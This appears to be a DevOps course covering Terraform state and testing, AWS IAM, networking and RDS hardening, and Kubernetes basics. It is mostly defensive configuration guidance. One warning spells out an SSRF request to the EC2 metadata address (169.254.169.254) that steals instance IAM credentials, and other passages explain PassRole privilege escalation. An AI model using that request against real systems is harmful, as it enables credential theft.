| **`variable`** | Typed input parameter with `validation {}` | Always type strictly (`string`, `list(string)`, `object(...)`); mark secrets `sensitive = true` *(note: still stored in state!)* |
| **`locals`** | Computed expressions & shared naming/tag maps | Eliminate copy-pasted string interpolation |
| **`output`** | Exported values across root stacks or tests | Expose IDs/ARNs needed by downstream layers (`vpc_id`, `subnet_ids`) |
| **Expressions & Functions** | `for_each`, `merge`, `cidrsubnet`, `coalesce`, `try` | **Prefer `for_each` over `count` for named lists** — removing index `0` in `count` destroys and recreates every subsequent resource! |
| **Modules (`modules/*`)** | Reusable, opinionated infrastructure blueprints | Pin external registry modules to exact versions/SHAs; keep root envs thin |

## 10.3 State Files, Native S3 Locking & Multi-Environment Isolation

**`terraform.tfstate` is the heart — and top security risk — of Terraform:** it maps HCL addresses to real cloud IDs **and stores sensitive attributes (passwords, private keys, tokens) in plaintext JSON!**

> [!IMPORTANT]
> **Terraform `>= 1.10.0` Native S3 Locking (`use_lockfile = true`):** Older tutorials create a separate DynamoDB table just for Terraform state locking. Terraform 1.10+ (and OpenTofu) uses S3 **conditional writes (`If-None-Match`)** to write a `.tflock` lock object atomically inside the state bucket itself—eliminating DynamoDB cost, IAM permissions, and bootstrap complexity!

> [!NOTE]
> **AWS Provider `v6` Breaking Shift (`~> 6.0`):** Resources can now declare an inline `region = "us-west-2"` argument inside a single AWS provider configuration, reducing multi-region `provider` alias boilerplate. Imports also accept `@<regionID>` suffixes where needed.

### Workspaces vs. Directory-Per-Environment

| Approach | Blast Radius | Backend Isolation | Enterprise Recommendation |
| :--- | :--- | :--- | :--- |
| **CLI Workspaces (`default`, `staging`, `prod`)** | Shared backend bucket/key structure; easy to run `apply` in wrong workspace | Weak IAM boundary | Good for ephemeral PR preview envs only |
| **Directory-Per-Environment (`envs/{dev,staging,prod}/`)** | Explicit separate state keys & AWS accounts | **Strong IAM boundary** (CI for `dev` cannot read `prod` state!) | **Standard for production enterprises** |

---

<!-- SOURCE: chapters/phase_10_terraform/02_part2_testing_security_cicd.md -->

# Phase 10 (Part 2) — Lifecycle, Imports, Testing, Security & IaC CI/CD

## 10.4 Lifecycle Safety, Importing Existing Cloud Resources & Drift

- **`lifecycle` Meta-Arguments:**
  - `create_before_destroy = true` — essential on Security Groups/Launch Templates attached to live ALBs/ASGs so replacements never cause downtime!
  - `prevent_destroy = true` — blocks accidental deletion of **RDS**, **KMS keys**, **S3 backup buckets**, and **EKS clusters** during refactors.
  - `ignore_changes = [desired_count]` — prevents Terraform from reverting HPA/ASG/Argo CD dynamic replica scaling!
- **Importing Legacy Resources (`import {}` block):** Prefer declarative `import { to = aws_s3_bucket.logs; id = "my-bucket" }` blocks + `terraform plan -generate-config-out=generated.tf` over imperative `terraform import` CLI commands so imports are PR-reviewed and repeatable!
- **Refactoring Without Destruction (`moved {}`):** Renaming a module or converting `count` → `for_each`? Add a `moved { from = ...; to = ... }` block so Terraform renames state addresses *in place* with zero resource replacement!
- **Drift Detection:** Run a scheduled read-only **`terraform plan -detailed-exitcode`** CI job nightly (`exit 2` = drift detected!) to catch manual AWS console edits immediately.

## 10.5 Native Testing (`terraform test`), Security Scanning & CI/CD

1. **Native Unit/Mock Tests (`*.tftest.hcl`):** Introduced in Terraform 1.6+, **`terraform test`** with `mock_provider "aws" {}` validates CIDR calculations, tag defaults, encryption flags, and invalid-input rejections **in milliseconds with zero AWS credentials or cloud spend!**
2. **Static Security Policy Gates:** Run **`checkov`** and **`trivy config`** on every PR to catch public S3 buckets, unencrypted EBS/RDS, `0.0.0.0/0` SSH ingress, and missing KMS key rotation *before* merge!
3. **Keyless CI/CD Workflow (Phase 07):**
   - **On PR:** `fmt -check` → `validate` → `test` → `checkov`/`trivy config` → read-only **`plan`** posted as PR comment (using dedicated read-only OIDC role!).
   - **On merge to `main`:** Acquire protected GitHub `production` environment approval → assume apply OIDC role → **`apply tfplan`** (never re-run unreviewed plan at apply time!).
4. **Never commit secrets or `.tfstate`:** Add `*.tfstate*`, `*.tfvars` (with secrets), and `.terraform/` to `.gitignore`; manage RDS passwords with **`manage_master_user_password = true`** (Secrets Manager) rather than hardcoded strings in state!

## 10.6 Trade-Off Analysis & Production Troubleshooting

| Tool | Language | State Engine | Strength | Trade-Off |
| :--- | :--- | :--- | :--- | :--- |
| **Terraform `>=1.10`** | HCL | S3 `.tflock` / HCP | Largest provider ecosystem & hiring pool | BSL license for commercial SaaS forks |
| **OpenTofu** | HCL (drop-in) | S3 `.tflock` + **state encryption!** | CNCF/Linux Foundation OSS + native state encryption | Slight lag on newest vendor-only features |
| **AWS CDK** | TS / Python / Java | CloudFormation | Native loops, unit tests, L3 constructs | AWS-only; CloudFormation stack rollbacks |
| **Pulumi** | TS / Python / Go | Pulumi Cloud / S3 | Real programming language & IDE ergonomics | Smaller ops talent pool than HCL |

| Failure Symptom | Likely Root Cause | Diagnostic / Recovery Command | Prevention |
| :--- | :--- | :--- | :--- |
| **`Error acquiring the state lock`** | Crashed prior CI run left stale `.tflock` | Verify no active run first, then `terraform force-unlock <LOCK_ID>` | Always run Terraform inside CI with timeouts + cancel guards |
| **Unexpected destroy/replace in `plan`** | Changed `count` list index or renamed resource without `moved` | Read `# forces replacement` line in `plan` carefully! | Use `for_each`, `moved {}`, and `prevent_destroy = true` |
| **Provider checksum mismatch** | Missing or outdated `.terraform.lock.hcl` | `terraform providers lock -platform=linux_amd64 -platform=linux_arm64` | Commit `.terraform.lock.hcl` in Git |
| **Partial apply / corrupted remote state** | Timeout or IAM revoked mid-apply | Inspect S3 bucket version history + `terraform state list` | Enable S3 Versioning + Object Lock on state bucket |
| **`403 AccessDenied` on backend** | OIDC role missing `s3:PutObject`/`DeleteObject` for `.tflock` | Check CloudTrail `AccessDenied` event details | Scope backend IAM policy to exact state prefix + `.tflock` |

---

<!-- SOURCE: chapters/phase_10_terraform/03_project_10_terraform_aws.md -->

# Phase 10 (Part 3) — Industry Project 10: Reusable AWS Terraform Suite

```text
projects/phase-10-terraform-aws/
├── envs/prod/main.tf                 # Thin production root (S3 use_lockfile=true, AWS v6)
├── modules/
│   ├── secure_s3/main.tf             # KMS-encrypted, versioned, public-access-blocked S3
│   └── vpc/
│       ├── main.tf                   # 2-AZ public/private app/data VPC + NAT + routes
│       ├── variables.tf              # Typed inputs + CIDR validation
│       └── tests/vpc.tftest.hcl      # Native mock-provider unit tests
├── scripts/validate_tf_repo.py       # Offline static policy checker
└── tests/test_tf_project.py          # Automated Python test suite
```

## Complete Production Root Module (`projects/phase-10-terraform-aws/envs/prod/main.tf`)

```hcl
terraform {
  required_version = ">= 1.10.0"
  required_providers {
    aws = {
      source  = "hashicorp/aws"
      version = "~> 6.0"
    }
  }
  backend "s3" {
    bucket       = "nexusflow-tfstate-prod-replace-me"
    key          = "prod/foundation.tfstate"
    region       = "us-east-1"
    encrypt      = true
    use_lockfile = true
  }
}

provider "aws" {
  region = "us-east-1"
  default_tags {
    tags = {
      Environment = "prod"
      Platform    = "nexusflow"
      ManagedBy   = "terraform"
    }
  }
}

module "network" {
  source       = "../../modules/vpc"
  project_name = "nexusflow-prod"
  vpc_cidr     = "10.20.0.0/16"
  azs          = ["us-east-1a", "us-east-1b"]
  tags         = { CostCenter = "platform-core" }
}

resource "aws_kms_key" "artifacts" {
  description             = "KMS key for NexusFlow S3 artifacts and backups"
  enable_key_rotation     = true
  deletion_window_in_days = 30
  lifecycle { prevent_destroy = true }
}

module "backups_bucket" {
  source      = "../../modules/secure_s3"
  bucket_name = "nexusflow-backups-prod-replace-me"
  kms_key_arn = aws_kms_key.artifacts.arn
}
```

## Validation & Live Execution Commands

```bash
# Offline static & unit verification (zero AWS creds needed)
python projects/phase-10-terraform-aws/scripts/validate_tf_repo.py
python -m unittest discover -s projects/phase-10-terraform-aws/tests -v

# With Terraform >= 1.10 CLI installed locally
terraform -chdir=projects/phase-10-terraform-aws/modules/vpc init -backend=false
terraform -chdir=projects/phase-10-terraform-aws/modules/vpc test
terraform -chdir=projects/phase-10-terraform-aws/envs/prod init -backend=false
terraform -chdir=projects/phase-10-terraform-aws/envs/prod validate
```

- **Failure Simulation:** Remove `use_lockfile = true` or `prevent_destroy = true` in a temp copy and confirm `validate_tf_repo.py` fails immediately.

---

<!-- SOURCE: chapters/phase_10_terraform/04_exercises_and_interviews.md -->

# Phase 10 (Part 4) — Exercises and Interview Preparation

## 10.4 Practical Exercises (Section H)
- **Beginner:** (1) Compute 6 non-overlapping subnets using `terraform console` + `cidrsubnet()`; (2) compare `count` vs `for_each`; (3) add a variable `validation {}` rejecting non-RFC-1918 CIDRs; (4) run `terraform fmt -check -recursive`.
- **Intermediate:** (5) Run `terraform test` on `modules/vpc/tests/vpc.tftest.hcl` using `mock_provider "aws"`; (6) add a `modules/security_group` module with zero `0.0.0.0/0` SSH; (7) write a declarative `import {}` block with `-generate-config-out`; (8) scan with `checkov -d .` or `trivy config .`.
- **Advanced:** (9) Bootstrap the encrypted versioned S3 state bucket with `use_lockfile = true`; (10) migrate a legacy DynamoDB-locked backend to native S3 `.tflock`; (11) add an AWS Provider v6 inline multi-region replica bucket (`region = "us-west-2"`); (12) wire Phase 07's `06-terraform-cicd.yml` with OIDC plan/apply roles.

## 10.5 Interview Preparation (Section I)
1. **Why prefer `for_each` over `count`?** Removing index `0` in a `count`-indexed list shifts indices `1..N`, causing Terraform to **destroy and recreate** unrelated live resources! `for_each` keys resources stably by name/map key.
2. **How did S3 state locking change in Terraform 1.10+ / OpenTofu?** Setting **`use_lockfile = true`** uses native S3 `.tflock` conditional writes—eliminating the DynamoDB lock table entirely!
3. **Why avoid storing secrets in `terraform.tfstate`?** State persists attributes in plaintext even with `sensitive = true`. Encrypt the backend with KMS, restrict IAM access strictly, and use **ephemeral resources** (1.10+) or external secret ARNs!
4. **Workspaces vs. Directory-per-Environment?** Separate dirs (`envs/dev`, `envs/prod`) + separate AWS accounts/backends minimize blast radius far more safely than sharing one config across CLI workspaces.
5. **What changed in AWS Provider v6?** Resources accept an inline top-level **`region`** argument (eliminating alias boilerplate for multi-region stacks!) and `@<regionID>` import suffixes.
6. **What happens if a CI job gets killed mid-`terraform apply`?** State stays locked (`.tflock`) and resources may be half-created—prevent via `cancel-in-progress: false`! Recover by verifying cloud reality before carefully running `terraform force-unlock <LOCK_ID>`.

---

<!-- SOURCE: chapters/phase_10_terraform/05_phase10_summary_and_references.md -->

# Phase 10 Summary, Checkpoints, and Next Steps

- **All 20 of 20 topics completed:** Declarative DAG lifecycle, modules, `for_each` vs `count`, remote state security, **Terraform `>=1.10` S3 `use_lockfile = true`**, **AWS Provider `~>6.0`**, `moved`/`import`/`prevent_destroy`, `terraform test` mock providers, Checkov/Trivy IaC CI/CD, and troubleshooting.
- **Project 10:** `projects/phase-10-terraform-aws/` — verified offline via `validate_tf_repo.py` and `tests/test_tf_project.py` (`terraform apply` requires AWS credentials and a target state bucket).
- **Next:** Proceed to **Phase 11 — AWS Cloud Engineering** to deploy the highly available multi-AZ **NexusFlow** full-stack architecture on AWS.

---

<!-- SOURCE: chapters/phase_11_aws/01_part1_global_iam_compute_storage.md -->

# Phase 11 — AWS Cloud Engineering

> **Verified Phase 11 Baseline (December 2026):**  
> **IaC & Provider:** Terraform `>= 1.10.0`, AWS Provider `~> 6.0`  
> **Security Baseline:** IMDSv2 required, **TLS 1.3** ALB policy (`ELBSecurityPolicy-TLS13-1-2-2021-06`), **S3 Gateway Endpoint**, Secrets Manager managed RDS credentials (`manage_master_user_password = true`), confused-deputy IAM conditions  
> **Companion Project:** `projects/phase-11-aws-ha-fullstack/`

---

## 11.1 AWS Global Infrastructure, Shared Responsibility & IAM Security

### A. Regions, Availability Zones & Fault Isolation

AWS isolates failure domains across **Regions** (independent geographic clusters), **Availability Zones (AZs)** (1+ physically separated data centers with independent power, cooling, and redundant fiber `< 2 ms` apart), and **Edge Locations** (CloudFront/Route 53 PoPs). **Designing for Multi-AZ** survives a data-center outage automatically; **Multi-Region** (Phase 20) survives a regional catastrophe.

### B. IAM Policy Evaluation & High-Risk Gotchas

Every AWS API call passes through a strict evaluation order: **Explicit `Deny` ALWAYS wins** → Organizations SCPs → Resource-based policies → IAM Permission Boundaries → Session Policies → Identity-based `Allow` (default = implicit `Deny`!).

**Six Production IAM Rules Engineers Frequently Get Wrong:**
1. **Zero long-lived static access keys:** Use **OIDC federation** (GitHub Actions, Phase 07), **EKS Pod Identity** (Phase 12), or EC2/ECS **IAM Roles**.
2. **Confused-deputy protection:** Service trust policies (e.g., ECS, Glue, CloudTrail, Lambda) MUST constrain **`aws:SourceAccount`** and (where available) **`aws:SourceArn`**!
3. **`iam:PassRole` scoping:** Never grant `iam:PassRole` on `Resource: "*"` — scope strictly to target role ARNs + `iam:PassedToService` condition!
4. **Condition operator trap (`ForAllValues`):** `ForAllValues:*` evaluates to **`true` on an empty/missing context key**! Always pair with `"Null": { "key": "false" }`.
5. **1-hour STS role-chaining limit:** Chaining `AssumeRole` → `AssumeRole` caps session duration at **1 hour** maximum regardless of role `MaxSessionDuration`.
6. **Mandatory live validation:** Offline JSON syntax checks do **NOT** prove semantic correctness — always run **`aws accessanalyzer validate-policy`** in CI/staging before applying IAM policies!

> [!WARNING]
> **IMDSv2 Enforcement:** Always configure EC2 Launch Templates with `http_tokens = "required"` and `http_put_response_hop_limit = 1` (or `2` only if host-bridged containers genuinely require it). Legacy IMDSv1 allows a single SSRF vulnerability inside a web app to steal EC2 instance IAM credentials with a plain `GET http://169.254.169.254/...`!

## 11.2 Compute (EC2/AMIs/Lambda) & Storage (EBS/S3/KMS)

| Service | Primary Role in NexusFlow | Key Engineering Decision |
| :--- | :--- | :--- |
| **EC2 (`m8g`/`c8g` Graviton)** | EKS worker nodes, Kafka/Redis hosts, bastions | Graviton Arm64 typically delivers **20–40% better price-performance** than x86 |
| **Golden AMIs** | Immutable pre-hardened OS baselines | Bake Ubuntu 26.04/24.04 CIS controls + CloudWatch/OTel agent via Packer/Image Builder |
| **EBS (`gp3`)** | Persistent volumes for EC2/RDS/EKS PVCs | Default to **`gp3`** (cheaper + decoupled IOPS/throughput vs legacy `gp2`); **encrypt with KMS** |
| **S3** | Artifacts, DVC datasets, ML models, backups, logs | Block Public Access, enable Versioning + **Object Lock (WORM)** for backups, lifecycle to IA/Glacier |
| **AWS Lambda** | Event-driven glue (S3 resize, DLQ alerts, cleanup) | Best for bursty `< 15 min` tasks; avoid Lambda for steady high-RPS APIs or giant GPU LLMs |
| **KMS & Secrets Manager** | Envelope encryption + automatic credential rotation | Enable annual KMS key rotation; pair RDS with `manage_master_user_password = true` |

---

<!-- SOURCE: chapters/phase_11_aws/02_part2_networking_lb_rds_containers_finops.md -->

# Phase 11 (Part 2) — VPC Networking, Load Balancers, RDS, Containers & FinOps

## 11.3 Multi-Tier VPC Topology, Security Groups vs. NACLs

```mermaid
flowchart TB
    USR["Internet Users"] --> R53["Route 53 (DNS + Health Checks)"]
    R53 --> WAF["AWS WAF + ALB (Public Subnets, TLS 1.3, drop_invalid_header_fields)"]
    WAF --> APP["ECS Fargate / EKS / ASG (Private App Subnets, AZ-a & AZ-b)"]
    APP --> RDS[("RDS PostgreSQL 18 Multi-AZ (Private Data Subnets, No Public IP)")]
    APP -- "FREE Gateway Endpoint" --> S3[("Amazon S3 (Artifacts / Backups / DVC)")]
    APP -- "Outbound Only" --> NAT["NAT Gateway (Public Subnet -> IGW)"]
```

- **Three Subnet Tiers per AZ:**
  - **Public (`/24`):** ALB, NLB, NAT Gateways only — **zero databases or app servers!**
  - **Private App (`/20`):** EKS pods (AWS VPC CNI assigns real VPC IPs — `/24` exhausts fast!), ECS tasks, EC2 ASGs.
  - **Private Data (`/24`):** RDS PostgreSQL 18 Multi-AZ, ElastiCache Redis/Valkey, MSK/Kafka — isolated route table with zero internet route!
- **Security Groups vs. NACLs:**

| Control | **Security Groups (SGs)** | **Network ACLs (NACLs)** |
| :--- | :--- | :--- |
| **Scope** | Attached to ENIs (instance/pod/ALB/RDS) | Attached to entire subnets |
| **Statefulness** | **Stateful** (return traffic auto-allowed) | **Stateless** (must allow ephemeral ports `1024–65535`!) |
| **Rule Logic** | Allow-only; reference other SG IDs (`sg-app -> sg-rds:5432`) | Allow + explicit **Deny** (e.g., emergency IP block) |

## 11.4 Load Balancing, Auto Scaling, RDS & Compute Choices

- **ALB (Layer 7) vs. NLB (Layer 4):** Use **ALB** for HTTP/HTTPS/gRPC routing, WAF integration, TLS 1.3 termination, and **`drop_invalid_header_fields = true`** (blocks HTTP request smuggling!). Use **NLB** for ultra-low-latency TCP/UDP, static Elastic IPs, and TLS passthrough.
- **RDS PostgreSQL 18 Multi-AZ:** Synchronous standby in second AZ (`< 60s` automatic failover), **`storage_encrypted = true`**, **`publicly_accessible = false`**, **`deletion_protection = true`**, 14-day automated backups, **`manage_master_user_password = true`**, and **PgBouncer/RDS Proxy** ahead of spiky serverless/microservice pools!
- **Route 53 & CloudWatch:** Alias records (`A`/`AAAA`) point cleanly to ALBs at zero DNS query fee; pair CloudWatch alarms/logs/metrics with Phase 14's Prometheus/Grafana/OTel stack.
- **ECS Fargate vs. EKS vs. EC2 ASG:**

| Platform | Ops Complexity | Best Fit |
| :--- | :--- | :--- |
| **ECS on Fargate** | **Lowest** (zero node patching) | Small/medium AWS-native teams running 2–30 microservices |
| **Amazon EKS** | Higher (upgrades, CNI, add-ons) | Multi-service orgs, GPU LLM pools (`vLLM`), Helm/Argo CD/Kyverno ecosystems |
| **EC2 Auto Scaling Group** | Medium | Legacy JVM VMs, custom kernel tuning, specialized licensing |

## 11.5 AWS FinOps Levers & Troubleshooting Playbook

- **#1 Hidden Bill Killer — NAT Gateway Per-GB Data Fees:** Pods pulling ECR images, DVC datasets, or backups through NAT pay **`~$0.045/GB`**. Attach a **FREE S3 Gateway Endpoint** immediately (and DynamoDB Gateway Endpoint) to keep traffic inside AWS's backbone at **$0/GB**!
- **Compute Right-Sizing:** Migrate stateless Java/Python services to **Graviton (`m8g`/`c8g`/`db.t4g`)**; use **Savings Plans** for steady baseline and **Spot Instances** for fault-tolerant batch/CI/stateless workers.

| Symptom | Root Cause | Diagnostic Step | Fix |
| :--- | :--- | :--- | :--- |
| **ALB `502 Bad Gateway`** | App listening on `127.0.0.1` instead of `0.0.0.0`, or SG blocking port | Check Target Group health + app logs | Bind `0.0.0.0:8081`; allow `sg-alb -> sg-app:8081` |
| **ALB `504 Gateway Timeout`** | Slow downstream DB/LLM exceeding ALB `idle_timeout` (`60s` default) | Check TargetResponseTime metric + traces | Stream SSE tokens, raise idle timeout, fix slow query |
| **Private EC2 cannot pull S3/apt** | Missing NAT route or S3 Gateway Endpoint | `vpc-reachability-analyzer` + route table | Add `0.0.0.0/0 -> nat-gw` and S3 Gateway Endpoint |
| **Spike in NAT Gateway bill** | Large S3/ECR traffic traversing NAT | VPC Flow Logs top talkers | Attach S3 Gateway Endpoint; evaluate ECR VPC endpoints |
| **`AccessDenied` despite Allow policy** | Explicit Deny, SCP, Permission Boundary, or missing KMS grant | CloudTrail event + IAM Policy Simulator | Check all 6 IAM evaluation layers + KMS key policy |

---

<!-- SOURCE: chapters/phase_11_aws/03_project_11_aws_ha_fullstack.md -->

# Phase 11 (Part 3) — Industry Project 11: Highly Available AWS Full-Stack

```text
projects/phase-11-aws-ha-fullstack/
├── README.md
├── iam/
│   ├── app-secrets-policy.json          # Least-privilege KMS/Secrets read policy
│   └── ecs-task-execution-trust.json    # Confused-deputy guarded (aws:SourceAccount)
├── terraform/ha_stack.tf                # S3 Gateway EP, SG chain, TLS 1.3 ALB, RDS PG18 Multi-AZ
├── scripts/validate_aws_project.py      # Offline static checker
└── tests/test_aws_project.py            # Automated unit test suite (incl. negative checks)
```

## Key Security & HA Configuration Excerpts (`terraform/ha_stack.tf`)

```hcl
resource "aws_vpc_endpoint" "s3" {
  vpc_id            = var.vpc_id
  service_name      = "com.amazonaws.us-east-1.s3"
  vpc_endpoint_type = "Gateway"
  route_table_ids   = var.private_route_table_ids
}

resource "aws_lb" "edge" {
  name                       = "nexusflow-alb"
  load_balancer_type         = "application"
  security_groups            = [aws_security_group.alb.id]
  subnets                    = var.public_subnet_ids
  drop_invalid_header_fields = true
}

resource "aws_lb_listener" "https" {
  load_balancer_arn = aws_lb.edge.arn
  port              = 443
  protocol          = "HTTPS"
  ssl_policy        = "ELBSecurityPolicy-TLS13-1-2-2021-06"
  certificate_arn   = var.acm_cert_arn
  default_action {
    type             = "forward"
    target_group_arn = aws_lb_target_group.orders.arn
  }
}

resource "aws_db_instance" "postgres" {
  identifier                  = "nexusflow-prod-pg"
  engine                      = "postgres"
  engine_version              = "18"
  instance_class              = "db.t4g.medium"
  storage_type                = "gp3"
  storage_encrypted           = true
  kms_key_id                  = var.kms_key_arn
  multi_az                    = true
  publicly_accessible         = false
  manage_master_user_password = true
  backup_retention_period     = 14
  deletion_protection         = true
  lifecycle { prevent_destroy = true }
}
```

## Validation & Honest Scope Notice

```bash
python projects/phase-11-aws-ha-fullstack/scripts/validate_aws_project.py
python -m unittest discover -s projects/phase-11-aws-ha-fullstack/tests -v

# Mandatory cloud/AWS CLI step before production apply (NOT run offline here):
aws accessanalyzer validate-policy --policy-type IDENTITY_POLICY \
  --policy-document file://projects/phase-11-aws-ha-fullstack/iam/app-secrets-policy.json
aws accessanalyzer validate-policy --policy-type RESOURCE_POLICY \
  --policy-document file://projects/phase-11-aws-ha-fullstack/iam/ecs-task-execution-trust.json
```

> [!WARNING]
> Offline static checks verify JSON structure, `aws:SourceAccount`, wildcard rejection, and Terraform HA attributes, **but do NOT replace AWS IAM Access Analyzer `validate-policy` or `terraform plan` against a live AWS sandbox account.**

---

<!-- SOURCE: chapters/phase_11_aws/04_exercises_and_interviews.md -->

# Phase 11 (Part 4) — Exercises and Interview Preparation

## 11.6 Practical Exercises (Section H)
- **Beginner:** (1) Draw Shared Responsibility boundaries for EC2 vs Fargate vs RDS vs S3; (2) explain SG vs NACL on ephemeral return ports; (3) calculate NAT GW savings moving 5 TB/mo S3 backups onto an S3 Gateway Endpoint; (4) verify `aws accessanalyzer validate-policy` syntax.
- **Intermediate:** (5) Fix a vulnerable `ForAllValues` policy missing a `Null` check; (6) tighten an `iam:PassRole` `*` statement to exact role ARN + `iam:PassedToService`; (7) configure ALB + health check routing `/api/v1/orders` to ECS Fargate in private subnets; (8) set AWS Budgets alert at 80% forecast.
- **Advanced:** (9) Design Multi-AZ failover drill cutting over RDS Multi-AZ primary and measuring recovery time; (10) enable IMDSv2 enforcement across an ASG Launch Template; (11) migrate an x86 Java container to Graviton (`arm64`) multi-arch via Phase 07 Buildx; (12) complete an AWS Well-Architected Reliability & Cost check on `ha_stack.tf`.

## 11.7 Interview Preparation (Section I)
1. **Security Groups vs. NACLs?** SGs = stateful ENI allow-only firewall; NACLs = stateless subnet firewall supporting explicit `Deny` (must allow ephemeral return ports!).
2. **ALB vs. NLB?** ALB operates at L7 (HTTP/2, host/path routing, WAF, OIDC); NLB operates at L4 (ultra-low latency, static Elastic IPs, TCP/UDP passthrough).
3. **Why use an S3 VPC Gateway Endpoint?** Keeps S3 traffic off the public Internet AND eliminates NAT Gateway per-GB processing charges (**FREE endpoint!**).
4. **Why is `ForAllValues` dangerous without a `Null` check?** Evaluates to `true` when the request key is absent/empty (vacuous truth), unintentionally allowing unscoped requests!
5. **Why does `iam:PassRole` on `Resource: "*"` create privilege escalation?** Lets a principal launch EC2/Lambda/ECS attached to *any* role in the account—including Administrator!
6. **ECS Fargate vs. EKS?** Fargate wins on minimal ops for standard microservices; EKS wins for Kubernetes ecosystem portability, Helm/Argo CD, service mesh, and GPU AI operators (Phase 12!).
7. **IMDSv1 vs. IMDSv2?** IMDSv2 mandates session-oriented `PUT` token headers (`HttpTokens: required`), neutralizing SSRF metadata credential theft.
8. **What is the confused-deputy problem in IAM trust policies?** A service could be tricked by another AWS account into assuming your role; defend using `aws:SourceAccount` and `aws:SourceArn` conditions!

---

<!-- SOURCE: chapters/phase_11_aws/05_phase11_summary_and_references.md -->

# Phase 11 Summary, Checkpoints, and Next Steps

- **All 28 of 28 topics completed:** Global infrastructure, IAM evaluation & confused-deputy guards, EC2/Graviton/IMDSv2, EBS `gp3`/S3 Object Lock/KMS, 3-tier VPC + **FREE S3 Gateway Endpoint**, SG vs NACL, TLS 1.3 ALB (`drop_invalid_header_fields`), NLB, **RDS PostgreSQL 18 Multi-AZ** (`manage_master_user_password`), Route 53, ECS/EKS/Lambda trade-offs, and FinOps.
- **Project 11:** `projects/phase-11-aws-ha-fullstack/` — offline validator + unit test suite passing (live AWS IAM Access Analyzer `validate-policy` required before production apply).
- **Next:** Proceed to **Phase 12 — Kubernetes and Advanced Container Orchestration** on **Amazon EKS `1.37` / Kubernetes `v1.38`**.

---

<!-- SOURCE: chapters/phase_12_kubernetes/01_part1_architecture_workloads_gateway.md -->

# Phase 12 — Kubernetes and Advanced Container Orchestration

> **Verified Phase 12 Baseline (December 2026):**  
> **Kubernetes:** **`v1.38`** | **Amazon EKS:** **`1.37`** (`1.35–1.37` standard support)  
> **Packaging & Traffic:** **Helm 4** (Helm 3 security EOL **Feb 10, 2027**) | **Gateway API `v1`** (`Gateway`/`HTTPRoute` — **`kubernetes/ingress-nginx` retired March 2026!**)  
> **Security & Auth:** **EKS Pod Identity** | **Pod Security Standards (`restricted`)** | Default-deny `NetworkPolicy`  
> **Companion Project:** `projects/phase-12-kubernetes-eks/`

---

## 12.1 Control Plane, Worker Nodes & Request Lifecycle

Kubernetes is a **declarative reconciliation engine** operating over an etcd-backed REST API. Every `kubectl apply` simply writes desired state; controllers continuously drive actual cluster state to match.

```mermaid
flowchart TB
    DEV["kubectl / Helm 4 / Argo CD"] --> API["kube-apiserver (AuthN, AuthZ/RBAC, Admission/Kyverno)"]
    API <--> ETCD[("etcd (Raft Quorum — Cluster Source of Truth)")]
    SCH["kube-scheduler (Filter -> Score -> Bind Node)"] <--> API
    CM["kube-controller-manager (ReplicaSet, Deployment, Job, Endpoints)"] <--> API

    subgraph NODE["Worker Node (Ubuntu / Bottlerocket / AL2023)"]
        KBL["kubelet (Syncs PodSpecs -> containerd)"]
        KPX["kube-proxy / Cilium eBPF (Service VIP routing)"]
        CTD["containerd (OCI runtime -> Pod + Pause container)"]
    end

    API <--> KBL
    KBL --> CTD
    API <--> KPX
```

- **Control Plane Components:**
  - **`kube-apiserver`:** The *only* component talking directly to `etcd`; enforces Authentication, RBAC, Mutating/Validating Admission (including **Kyverno `v1.20.0`**), and schema validation.
  - **`etcd`:** Raft-consistent key-value database storing all cluster objects. If `etcd` loses quorum, **existing pods keep serving traffic**, but no scheduling, scaling, secret updates, or mutations work!
  - **`kube-scheduler`:** Picks the optimal node using filtering (CPU/RAM/taints/affinity) + scoring (zone spread, bin-packing).
  - **`kube-controller-manager`:** Hosts reconciliation loops keeping `ReplicaSets`, `Deployments`, `EndpointSlices`, and `Jobs` converged.
- **Worker Node Components:** **`kubelet`** manages pod lifecycles via CRI (`containerd`) and executes probes; **`kube-proxy`** (or **Cilium eBPF** replacing `iptables`) programs Service VIP forwarding.

## 12.2 Workloads, Storage, Config, Health Probes & Gateway API

| Object | Primary Role | Production Note |
| :--- | :--- | :--- |
| **`Pod` / `ReplicaSet`** | Atomic scheduling unit / replica maintainer | Never deploy naked Pods in prod — use Controllers |
| **`Deployment`** | Stateless microservices (`order-service`, FastAPI) | Set `maxUnavailable: 0, maxSurge: 1` for zero-downtime rolling updates |
| **`StatefulSet`** | Stateful databases/queues (Kafka, Qdrant, Postgres) | Stable DNS (`pod-0.svc`) + per-replica PVCs (`volumeClaimTemplates`) |
| **`DaemonSet`** | One pod per node (OTel collector, Fluent Bit, GPU exporter) | Tolerate node taints if monitoring control/GPU nodes |
| **`Job` / `CronJob`** | Batch ETL, DB migrations, scheduled cleanup | Set `backoffLimit`, `activeDeadlineSeconds`, `concurrencyPolicy: Forbid` |
| **`ConfigMap` / `Secret`** | Non-sensitive config vs Base64-encoded secrets | **Base64 ≠ encryption!** Enable KMS envelope encryption on `etcd` + ESO/OpenBao! |
| **`PV` / `PVC` / `StorageClass`** | Persistent block/file storage (`gp3` CSI driver) | Always set `volumeBindingMode: WaitForFirstConsumer` for AZ alignment |
| **`Gateway` / `HTTPRoute`** | **Gateway API `v1`** L7 TLS/path/header/canary routing | Supersedes classic `Ingress` & retired **`kubernetes/ingress-nginx`** |

### Health Probe Separation (Prevents Cascading Restarts!)

1. **`startupProbe`:** Gives slow Spring Boot JVMs up to `60s` (`failureThreshold: 30 × periodSeconds: 2`) to initialize without `livenessProbe` killing the container mid-boot!
2. **`readinessProbe`:** Checks *can this pod accept traffic right now?* (May verify DB/cache connectivity.) Failure removes the pod from Service `EndpointSlice` cleanly—**zero pod restart!**
3. **`livenessProbe`:** Checks *is the process deadlocked?* **Strictly process-local!** Never check external databases inside `livenessProbe`, or a 10-second DB blip kills every app pod simultaneously!

> [!WARNING]
> **Why `kubernetes/ingress-nginx` Was Retired (March 2026):** The upstream community archived `kubernetes/ingress-nginx` in **March 2026** with no further security patches. Standardize all new clusters on **Gateway API `v1`** (Envoy Gateway, Cilium Gateway, or AWS Load Balancer Controller).

---

<!-- SOURCE: chapters/phase_12_kubernetes/02_part2_scaling_helm_security_eks.md -->

# Phase 12 (Part 2) — Scaling, Helm 4, Security, EKS & Troubleshooting

## 12.3 Autoscaling, Scheduling & Disruption Protection

| Control | Level | Trigger / Mechanism | Production Guidance |
| :--- | :--- | :--- | :--- |
| **HPA** | Pod replicas | CPU/RAM or custom PromQL/OTel metric | Set `minReplicas: 2` across AZs; pair JVM with `MaxRAMPercentage=75.0` |
